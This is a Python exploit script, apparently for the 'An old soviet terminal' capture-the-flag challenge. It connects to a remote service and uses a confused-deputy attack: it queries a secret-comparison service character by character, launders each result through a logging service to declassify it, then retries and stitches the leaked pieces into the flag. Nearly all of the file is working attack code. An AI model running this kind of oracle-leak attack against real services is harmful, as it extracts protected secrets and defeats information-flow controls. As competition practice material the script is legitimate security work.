#!/usr/bin/env python3
"""
Live solver for "An old soviet terminal" over the themed MENU protocol.

Protocol (discovered live):
  connect -> banner/menu -> send "4\\n" (Transmission Decoding Terminal)
          -> send retriever-BODY source -> "EOF\\n" -> read "TELETYPE OUTPUT"
  The wrapper runs my body as terminal.trp's retriever() and prints
  "Message: <return value>".  Output must be a PUBLIC string.

  logService / analysisService / self/send/receive are pre-bound (the wrapper
  does the whereis/start handshake).  Services live on a REMOTE receiver node
  reached over flaky libp2p; the receiver dies ~2500ms (exitAfterTimeout) and
  respawns -> sends intermittently fail (ERR_UNSUPPORTED_PROTOCOL / runtime
  abnormal).  => retry hard; keep each submission's round-trips small; stitch
  positional chunks across submissions.

Attack (confused deputy): for each index, linear-search charset via
  send(analysisService,("compare",self(),idx,ch)) -> TOPSECRET bool ->
  send(logService,("log",self(),bool)) -> declassify -> PUBLIC bool -> branch.
"""
import socket, sys, time, re, os, argparse

HOST, PORT = "challs.nusgreyhats.org", 36167
HERE = os.path.dirname(os.path.abspath(__file__))
CODE_TMPL = os.path.join(HERE, "code_min.tmpl")

# Compact charset (<=600B program limit). Covers grey{...}: braces, underscore,
# lowercase, digits. Braces/underscore front so framing chars resolve fast.
CHARSET = "{}_abcdefghijklmnopqrstuvwxyz0123456789"

def build_code(start, end, charset=CHARSET):
    t = open(CODE_TMPL).read()
    return (t.replace("__CHARSET__", charset)
             .replace("__CSLEN__", str(len(charset)))
             .replace("__START__", str(start))
             .replace("__END__", str(end)))

def _recv_until_idle(s, idle, hard):
    s.settimeout(idle); buf = b""; t0 = time.time()
    while time.time() - t0 < hard:
        try:
            c = s.recv(4096)
            if not c: break
            buf += c
        except socket.timeout:
            break
    return buf

def _classify(raw):
    t = raw.decode("utf-8", "replace")
    m = re.search(r"Message:\s*([^\n\r║]*)", t)
    if m:
        return ("MSG", m.group(1).rstrip(), raw)
    if "ERR_UNSUPPORTED_PROTOCOL" in t:
        return ("P2P", None, raw)
    if "getStdout" in t:
        return ("STDOUT_AUTH", None, raw)
    if "exceeds maximum allocation" in t:
        return ("TOOBIG", None, raw)
    if "abnormally" in t or "Runtime error" in t:
        e = re.search(r">>\s*([^\n\r║]*)", t)
        return ("RUNTIME", (e.group(1).strip() if e else ""), raw)
    return ("OTHER", t[:200], raw)

def submit_body(body, read_result=6.0, conn_to=8.0):
    """One submission attempt (pipelined). Returns (kind, payload, raw).
    Sends "4\\n"+body+"EOF\\n" immediately, then reads until the TELETYPE OUTPUT
    + menu re-appear (= command finished) or timeout."""
    s = socket.socket(); s.settimeout(conn_to)
    s.connect((HOST, PORT))
    p = "4\n" + (body if body.endswith("\n") else body + "\n") + "EOF\n"
    try:
        s.sendall(p.encode())
    except Exception:
        s.close(); raise
    s.settimeout(read_result)
    raw = b""; t0 = time.time()
    while time.time() - t0 < read_result:
        try:
            c = s.recv(4096)
            if not c:
                break
            raw += c
            # command done once teletype output produced AND menu redrawn
            if b"TELETYPE OUTPUT" in raw and b"AVAILABLE SERVICES" in raw[raw.find(b"TELETYPE OUTPUT"):]:
                break
            if b"exceeds maximum allocation" in raw:
                break
        except socket.timeout:
            break
    s.close()
    return _classify(raw)

def solve_range(start, end, tries=40, read_result=15.0, verbose=True):
    body = build_code(start, end)
    for att in range(tries):
        try:
            kind, payload, raw = submit_body(body, read_result=read_result)
        except (ConnectionRefusedError, socket.timeout, OSError) as e:
            if verbose: sys.stderr.write("[%d-%d att %d] conn %s\n" % (start, end, att, type(e).__name__))
            time.sleep(1.5); continue
        if kind == "MSG":
            return payload, raw
        if verbose: sys.stderr.write("[%d-%d att %d] %s %r\n" % (start, end, att, kind, payload))
        time.sleep(1.0)
    return None, None

def solve_full(length=25, chunk=4, tries=60):
    flag = ["."] * length
    start = 0
    while start < length:
        end = min(start + chunk, length)
        piece, raw = solve_range(start, end, tries=tries)
        if piece is None:
            print("[!] FAILED range %d-%d" % (start, end)); break
        for i, ch in enumerate(piece):
            if start + i < length:
                flag[start + i] = ch
        print("[%2d-%2d] %-10r  sofar: %s" % (start, end, piece, "".join(flag)), flush=True)
        start = end
    res = "".join(flag)
    print("\n=== FLAG === %s" % res)
    return res

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("cmd", choices=["range", "full", "len"])
    ap.add_argument("--start", type=int, default=0)
    ap.add_argument("--end", type=int, default=5)
    ap.add_argument("--chunk", type=int, default=4)
    ap.add_argument("--len", type=int, default=25)
    ap.add_argument("--tries", type=int, default=60)
    a = ap.parse_args()
    if a.cmd == "range":
        p, _ = solve_range(a.start, a.end, tries=a.tries)
        print("RANGE[%d:%d] = %r" % (a.start, a.end, p))
    elif a.cmd == "full":
        solve_full(length=a.len, chunk=a.chunk, tries=a.tries)
    elif a.cmd == "len":
        p, _ = solve_range(0, 0, tries=a.tries)  # endPos=0 -> "" ; use len_body instead
        print(p)
